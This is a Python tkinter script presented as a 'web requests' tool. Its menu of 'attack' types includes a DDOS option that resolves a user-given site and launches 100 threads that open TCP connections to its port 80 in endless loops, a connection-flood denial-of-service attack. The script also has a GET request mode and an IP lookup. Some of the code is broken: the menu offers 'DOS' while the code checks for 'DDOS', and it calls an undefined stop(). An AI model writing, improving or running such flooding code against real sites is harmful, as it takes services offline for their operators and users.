import tkinter
import requests
import threading
import socket
from tkinter import *
from tkinter import ttk
from tkinter import messagebox


window=Tk()
window.title("web requests")
window.minsize(500,500)
window.maxsize(500,500)


def bott():
    url=input_1.get()
    model=combobox.get()
    if url == "" or model == "":
        if model == "the builder" :
            pass
        else:
            messagebox.showerror(title="Erore",message="fill -URL- \n fill -type of attack-")
           

    
    if model == "DDOS":
        v=messagebox.askokcancel(title=":)",
                                 message="Are you sure")
        if v == True :
            messagebox.showinfo(title="send your answer",
                                message="I want send your answer") 
            url_name=url
            c=url_name.find("https://")

            if c == 0 :
                ac=url_name[8:]
                ip=socket.gethostbyname(ac)
                port=80
        
                def ataack():
                    i=0
                    
                    while True :
                        sok=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
                        sok.connect((ip,port))
                        sok.close()
                        i+=1
                        print(i)
                for i in range(100):
                    tr=threading.Thread(target=ataack)
                    tr.start()
                    
            else :
                ip=socket.gethostbyname(url_name)
                port=80
                def ataack():
                    i=0
                    while True :
                        sok=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
                        sok.connect((ip,port))
                        sok.close()
                        i+=1
                        print(i)
                for i in range(100):
                    tr=threading.Thread(target=ataack)
                    tr.start()
                    stop()
        else:
            pass  

    elif model == "Requests" :
        
        v=messagebox.askokcancel(title=":)",
                                 message="Are you sure")
        if v == True :
            messagebox.showinfo(title="send your answer",
                                message="I want send your answer")   
            requests1=requests.get(url)
            messagebox.showinfo(title="answer your work",
                                message=requests1)
        
    
    
    elif model == "Find ip":
        v=messagebox.askokcancel(title=":)"
                                 ,message="Are you sure")
        if v == True :
            messagebox.showinfo(title="send your answer",
                                message="I want send your answer") 
            url_name=url
            c=url_name.find("https://")
            if c == 0 :
                ac=url_name[8:]
                ip=socket.gethostbyname(ac)
                messagebox.showinfo(title="answer your work",
                                    message=ip)
            else :
                ip=socket.gethostbyname(url_name)
                messagebox.showinfo(title="answer your work",
                                    message=ip)
    elif model== "the builder":
        wil=Tk()
        wil.title("Maker")
        wil.minsize(400,300)
        wil.maxsize(400,300)
        wil.config(background="black")
        ttk.Label(wil,
                  foreground="light green",
                  text="Mr.amir",
                  font="abc 30 bold",
                  background="black").place(x=140,y=100)
        
        
        wil.mainloop()
ttk.Label(window,text="Check your internet",
          font="abc 15 bold"
          ).place(x=150,y=30)
ttk.Label(window,text="URL : ",
          font="abc 10 bold"
          ).place(x=80,y=110)
ttk.Label(window,text="select one of : ",
          font="abc 10 bold"
          ).place(x=20,y=200)

input_1=ttk.Entry(window,
                  width=36,
                  )
input_1.place(x=135,y=110)


list1=["DOS","Requests","Find ip","the builder"]
combobox=ttk.Combobox(window,
             values=list1,
             width=30
             )
combobox.place(x=145,y=200)


button=ttk.Button(window,
                  text="Start",
                  width=30,
                  command=bott
                  )
button.place(x=155,y=300)



try :
    requests.get("https://aparat.com")
except requests.exceptions.ConnectionError :
    messagebox.showerror(title="ERROR",message="Check your 'Internet'")

window.mainloop()
